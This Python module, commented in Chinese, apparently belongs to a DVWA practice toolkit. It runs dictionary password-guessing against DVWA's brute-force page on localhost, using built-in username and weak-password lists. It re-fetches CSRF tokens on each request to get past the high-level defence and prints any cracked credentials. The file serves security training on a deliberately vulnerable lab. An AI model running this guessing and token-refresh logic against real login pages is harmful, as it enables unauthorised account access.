"""DVWA 暴力破解（口令字典攻击）。

与 SQL 注入模块共用同一套 cookie 解析、控制台和 Web 任务框架，协议依据本版
DVWA 源码（vulnerabilities/brute/source/*.php）实测确定：

  low / medium  GET  ?username=X&password=Y&Login=Login
  high          同上 + &user_token=<每次刷新>

  成功回显: <p>欢迎使用密码保护区 {user}</p>
  失败回显: <pre><br />用户名或密码不正确.</pre>

  注意：medium 每次失败 sleep(2)，high 每次失败 sleep(rand(0,3))，
  所以字典越大耗时越线性增长——开跑前会给出预估。
"""

from __future__ import annotations

import itertools
import random
import re
import time
from dataclasses import dataclass, field
from urllib.parse import urlparse

import requests

from .client import LEVELS, AuthError, TargetError, parse_cookie_string
from .console import Console

DEFAULT_TARGET = "http://127.0.0.1/vulnerabilities/brute/"

#: 常见用户名（含 DVWA 自带的五个账号）
DEFAULT_USERNAMES: tuple[str, ...] = (
    "admin",
    "administrator",
    "root",
    "user",
    "test",
    "guest",
    "gordonb",
    "pablo",
    "smithy",
    "1337",
    "dvwa",
    "john",
)

#: 常见弱口令
DEFAULT_PASSWORDS: tuple[str, ...] = (
    "password",
    "123456",
    "password123",
    "admin",
    "root",
    "12345678",
    "qwerty",
    "letmein",
    "abc123",
    "charley",
    "111111",
    "iloveyou",
    "welcome",
    "passw0rd",
    "dvwa",
)

#: 成功 / 失败标记（中文界面为主，附英文兼容其它语言包）
SUCCESS_MARKERS = (
    "欢迎使用密码保护区",
    "欢迎来到密码保护区域",
    "Welcome to the password protected area",
)
FAILURE_MARKERS = (
    "用户名或密码不正确",
    "Username and/or password incorrect",
)
CSRF_MARKERS = ("CSRF令牌不正确", "CSRF token is incorrect")

TOKEN_RE = re.compile(r"""name=['"]user_token['"]\s+value=['"]([^'"]+)['"]""", re.I)
AVATAR_RE = re.compile(r"""<img\s+src=["']([^"']+)["']""", re.I)


# --------------------------------------------------------------------------
# 数据结构
# --------------------------------------------------------------------------
@dataclass
class Attempt:
    index: int
    username: str
    password: str
    success: bool
    elapsed: float
    status: int
    note: str = ""


@dataclass
class BruteResult:
    target: str
    level: str
    total: int = 0
    tried: int = 0
    hits: list[dict] = field(default_factory=list)
    requests: int = 0
    elapsed: float = 0.0
    csrf: bool = False
    aborted: bool = False
    error: str | None = None


# --------------------------------------------------------------------------
# 字典
# --------------------------------------------------------------------------
def build_wordlist(
    users: list[str] | None = None,
    passwords: list[str] | None = None,
    order: str = "password",
    limit: int = 400,
    shuffle: bool = False,
) -> list[tuple[str, str]]:
    """生成 (用户名, 密码) 组合。

    order="password"（默认）先遍历密码、再遍历用户——弱口令通常能在前几十次命中；
    order="user" 反过来，适合针对固定账号做深度爆破。
    """
    users = [u for u in (users or DEFAULT_USERNAMES) if u]
    passwords = [p for p in (passwords or DEFAULT_PASSWORDS) if p]
    if order == "user":
        combos = list(itertools.product(users, passwords))
    else:
        combos = [(u, p) for p, u in itertools.product(passwords, users)]
    if shuffle:
        random.shuffle(combos)
    return combos[: max(1, limit)]


def load_lines(path: str) -> list[str]:
    """从文件读取字典（一行一个，忽略空行与 # 注释）。"""
    out: list[str] = []
    with open(path, "r", encoding="utf-8", errors="replace") as handle:
        for line in handle:
            item = line.strip()
            if not item or item.startswith("#"):
                continue
            out.append(item)
    return out


def estimate_seconds(level: str, attempts: int, delay: float = 0.0) -> float:
    """按级别估算耗时（medium/high 有服务端 sleep）。"""
    per_attempt = {"medium": 2.0, "high": 1.5}.get(level, 0.0)
    return round(attempts * (per_attempt + delay), 1)


def report_hits(console: Console, hits: list[dict]) -> None:
    """逐字段精确打印命中凭据：用户名、密码各占一行，原样输出不做任何加工。"""
    for index, hit in enumerate(hits, start=1):
        tag = f"凭据 {index} " if len(hits) > 1 else ""
        console.write("    " + console.paint(f"{tag}用户名", "dim") + f": {hit.get('username', '')}")
        console.write("    " + console.paint(f"{tag}密码  ", "dim") + f": {hit.get('password', '')}")
        console.write(
            "    " + console.paint(f"{tag}命中于", "dim") + f": 第 {hit.get('attempt', 0)} 次尝试"
        )
        avatar = hit.get("avatar") or ""
        if avatar:
            console.write("    " + console.paint(f"{tag}头像  ", "dim") + f": {avatar}")


# --------------------------------------------------------------------------
# 会话
# --------------------------------------------------------------------------
class BruteSession:
    """一个保持 DVWA 会话（PHPSESSID + security）的轻量 HTTP 客户端。"""

    def __init__(
        self,
        target: str,
        cookies: dict[str, str],
        level: str = "low",
        timeout: float = 15.0,
        delay: float = 0.0,
        console: Console | None = None,
    ) -> None:
        self.base_url = target
        self.level = level
        self.timeout = timeout
        self.delay = delay
        self.console = console or Console(color=False)
        self.request_count = 0
        self.elapsed_accum = 0.0

        self.session = requests.Session()
        self.session.trust_env = False   # 不走系统代理，回环直连
        host = urlparse(target).hostname or "127.0.0.1"
        for name, value in cookies.items():
            self.session.cookies.set(name, value, domain=host, path="/")
        # 难度同样由 cookie 决定
        self.session.cookies.set("security", level, domain=host, path="/")
        self.session.headers.update(
            {
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) DSH-SQLiTool/brute",
                "Referer": target,
                "Accept": "text/html,application/xhtml+xml",
            }
        )

    # -- 基础请求 ------------------------------------------------------
    def get(self, params: dict | None = None, follow: bool = False) -> requests.Response:
        if self.delay:
            time.sleep(self.delay)
        started = time.perf_counter()
        try:
            response = self.session.get(
                self.base_url,
                params=params,
                timeout=self.timeout,
                allow_redirects=False,
            )
        except requests.RequestException as exc:
            raise TargetError(f"请求失败: {exc}") from exc
        finally:
            self.elapsed_accum += time.perf_counter() - started
        self.request_count += 1
        return response

    def warmup(self) -> str:
        """取一次页面：确认登录态，并返回 CSRF token（high 级别需要）。"""
        response = self.get()
        if self._is_auth_redirect(response):
            raise AuthError("会话已失效，目标跳转回 login.php")
        if response.status_code >= 400:
            raise TargetError(f"目标返回 HTTP {response.status_code}")
        token = TOKEN_RE.search(response.text)
        return token.group(1) if token else ""

    @staticmethod
    def _is_auth_redirect(response: requests.Response) -> bool:
        if response.status_code not in (301, 302, 303, 307, 308):
            return False
        location = response.headers.get("Location", "")
        return "login.php" in location

    # -- 判定 ----------------------------------------------------------
    @staticmethod
    def judge(body: str) -> tuple[bool, bool, str]:
        """返回 (是否命中, 是否命中失败标记, 备注)。"""
        for marker in SUCCESS_MARKERS:
            if marker in body:
                return True, False, ""
        for marker in FAILURE_MARKERS:
            if marker in body:
                return False, True, ""
        for marker in CSRF_MARKERS:
            if marker in body:
                return False, False, "CSRF 校验失败"
        return False, False, "响应无法识别"


# --------------------------------------------------------------------------
# 引擎
# --------------------------------------------------------------------------
class BruteEngine:
    def __init__(
        self,
        target: str = DEFAULT_TARGET,
        cookie: str | dict | None = None,
        level: str = "low",
        timeout: float = 15.0,
        delay: float = 0.0,
        console: Console | None = None,
    ) -> None:
        if level not in LEVELS:
            raise ValueError(f"level 只能是 {list(LEVELS)}")
        cookies = cookie if isinstance(cookie, dict) else parse_cookie_string(cookie)
        self.console = console or Console(color=False)
        self.session = BruteSession(
            target=target,
            cookies=cookies,
            level=level,
            timeout=timeout,
            delay=delay,
            console=self.console,
        )
        self.level = level
        self.target = target
        self.token = ""
        self.result = BruteResult(target=target, level=level)

    # -- 对外 ---------------------------------------------------------
    def run(
        self,
        combos: list[tuple[str, str]],
        stop_on_hit: bool = True,
        progress_every: int = 10,
    ) -> BruteResult:
        started = time.perf_counter()
        self.result.total = len(combos)
        self.result.csrf = self.level == "high"
        self.token = self.session.warmup()
        if self.level == "high" and not self.token:
            self.console.warn("未取到 CSRF token，high 级别可能会失败")

        for index, (username, password) in enumerate(combos, start=1):
            success, note = self._attempt(username, password)
            self.result.tried = index
            if success:
                avatar = self._last_avatar or ""
                self.result.hits.append(
                    {
                        "username": username,
                        "password": password,
                        "attempt": index,
                        "avatar": avatar,
                    }
                )
                self.console.ok(
                    f"命中 | 用户名: {username} | 密码: {password} | 第 {index} 次尝试"
                )
                if stop_on_hit:
                    break
            elif index % progress_every == 0:
                self.console.info(
                    f"进度 {index}/{len(combos)} | 最近尝试 用户名={username} 密码={password}"
                    + (f" | {note}" if note else "")
                )
        self.result.elapsed = round(time.perf_counter() - started, 2)
        self.result.requests = self.session.request_count
        return self.result

    # -- 内部 ---------------------------------------------------------
    _last_avatar: str = ""

    def _attempt(self, username: str, password: str) -> tuple[bool, str]:
        params = {"username": username, "password": password, "Login": "Login"}
        if self.level == "high":
            if not self.token:
                self._refresh_token()
            params["user_token"] = self.token

        response = self.session.get(params)
        self._last_avatar = ""

        # 登录态失效
        if BruteSession._is_auth_redirect(response):
            raise AuthError("会话已失效，目标跳转回 login.php")

        # high 级别：token 过期会被 302 打回 index.php，重取一次再试
        if response.status_code in (301, 302, 303, 307, 308):
            if self.level == "high":
                self.console.debug("CSRF token 失效，重新获取后重试")
                self._refresh_token()
                params["user_token"] = self.token
                response = self.session.get(params)
                if BruteSession._is_auth_redirect(response):
                    raise AuthError("会话已失效，目标跳转回 login.php")
            else:
                raise TargetError(
                    f"目标返回跳转（HTTP {response.status_code}），可能是会话或难度设置异常"
                )

        body = response.text or ""
        success, matched_failure, note = BruteSession.judge(body)
        if success:
            # 头像取成功提示之后的第一个 <img>，避免误抓页面 logo
            anchor = -1
            for marker in SUCCESS_MARKERS:
                anchor = body.find(marker)
                if anchor >= 0:
                    break
            found = AVATAR_RE.search(body, anchor if anchor >= 0 else 0)
            if found:
                self._last_avatar = found.group(1)
        else:
            self._last_avatar = ""

        # high：每次响应都会重新生成 token，直接接着用，省一次请求
        if self.level == "high":
            token = TOKEN_RE.search(body)
            if token:
                self.token = token.group(1)

        if not success and not matched_failure and response.status_code >= 400:
            return False, f"HTTP {response.status_code}"
        return success, note

    def _refresh_token(self) -> str:
        response = self.session.get()
        if BruteSession._is_auth_redirect(response):
            raise AuthError("会话已失效，目标跳转回 login.php")
        token = TOKEN_RE.search(response.text or "")
        self.token = token.group(1) if token else ""
        return self.token


# --------------------------------------------------------------------------
# 一站式入口（CLI / Web 共用）
# --------------------------------------------------------------------------
def run_brute(args, console: Console) -> dict:
    """按参数对象执行一次字典攻击，返回结构化结果（供 CLI 与 Web 复用）。"""
    level = getattr(args, "level", "low")
    users = split_list(getattr(args, "users", None))
    passwords = split_list(getattr(args, "passwords", None))
    user_list = getattr(args, "user_list", None)
    pass_list = getattr(args, "pass_list", None)
    if user_list:
        users = load_lines(user_list)
        console.info(f"用户名字典: {user_list}（{len(users)} 条）")
    if pass_list:
        passwords = load_lines(pass_list)
        console.info(f"密码字典: {pass_list}（{len(passwords)} 条）")

    combos = build_wordlist(
        users=users or None,
        passwords=passwords or None,
        order=getattr(args, "order", "password") or "password",
        limit=int(getattr(args, "max_attempts", 400) or 400),
        shuffle=bool(getattr(args, "shuffle", False)),
    )
    if not combos:
        raise TargetError("字典为空，没有可尝试的组合")

    console.kv("目标", args.target)
    console.kv("级别", level)
    console.kv(
        "字典",
        f"{len(users or DEFAULT_USERNAMES)} 用户 × {len(passwords or DEFAULT_PASSWORDS)} 密码"
        f" → {len(combos)} 组（顺序: {'用户优先' if getattr(args, 'order', '') == 'user' else '密码优先'}）",
    )
    eta = estimate_seconds(level, len(combos), float(getattr(args, "delay", 0) or 0))
    if level in ("medium", "high"):
        console.warn(
            f"{level} 级别每次失败服务端会 sleep（medium 固定 2s / high 随机 0~3s），"
            f"最坏耗时 ≈ {eta}s"
        )
    else:
        console.kv("预计耗时", f"≈ {eta}s")

    engine = BruteEngine(
        target=args.target,
        cookie=getattr(args, "cookie", None),
        level=level,
        timeout=float(getattr(args, "timeout", 15) or 15),
        delay=float(getattr(args, "delay", 0) or 0),
        console=console,
    )
    result = engine.run(
        combos,
        stop_on_hit=not bool(getattr(args, "all", False)),
        progress_every=int(getattr(args, "progress_every", 10) or 10),
    )

    hits = result.hits
    entry = {
        "mode": "brute",
        "level": level,
        "target": args.target,
        "vulnerable": bool(hits),
        "technique": "dictionary",
        "requests": result.requests,
        "total": result.total,
        "tried": result.tried,
        "hits": hits,
        "hit_count": len(hits),
        "elapsed": result.elapsed,
        "csrf": result.csrf,
        "wordlist": {
            "users": len(users or DEFAULT_USERNAMES),
            "passwords": len(passwords or DEFAULT_PASSWORDS),
            "combos": len(combos),
            "order": getattr(args, "order", "password") or "password",
        },
        "error": None,
    }
    if hits:
        console.ok(f"共命中 {len(hits)} 组凭据，用了 {result.tried} 次尝试")
        report_hits(console, hits)
    else:
        console.warn(f"字典跑完未命中（{result.tried} 次尝试）")
    return entry


def run_levels(args, console: Console) -> dict:
    """跑一个或多个级别，返回 {level: entry}。"""
    levels = list(LEVELS) if getattr(args, "level", "low") == "all" else [args.level]
    out: dict[str, dict] = {}
    for level in levels:
        console.section(f"[{level.upper()}] 字典攻击")
        args.level = level
        try:
            out[level] = run_brute(args, console)
        except (AuthError, TargetError) as exc:
            console.err(str(exc))
            out[level] = {
                "mode": "brute",
                "level": level,
                "target": args.target,
                "vulnerable": False,
                "technique": "dictionary",
                "requests": 0,
                "hits": [],
                "error": str(exc),
            }
    return out


def split_list(value) -> list[str]:
    """把 "a,b c;d" 这类输入拆成列表。"""
    if not value:
        return []
    if isinstance(value, (list, tuple)):
        return [str(item).strip() for item in value if str(item).strip()]
    return [item.strip() for item in re.split(r"[,\s;]+", str(value)) if item.strip()]


__all__ = [
    "DEFAULT_TARGET",
    "DEFAULT_USERNAMES",
    "DEFAULT_PASSWORDS",
    "SUCCESS_MARKERS",
    "FAILURE_MARKERS",
    "BruteEngine",
    "BruteSession",
    "BruteResult",
    "build_wordlist",
    "estimate_seconds",
    "load_lines",
    "report_hits",
    "run_brute",
    "run_levels",
    "split_list",
]
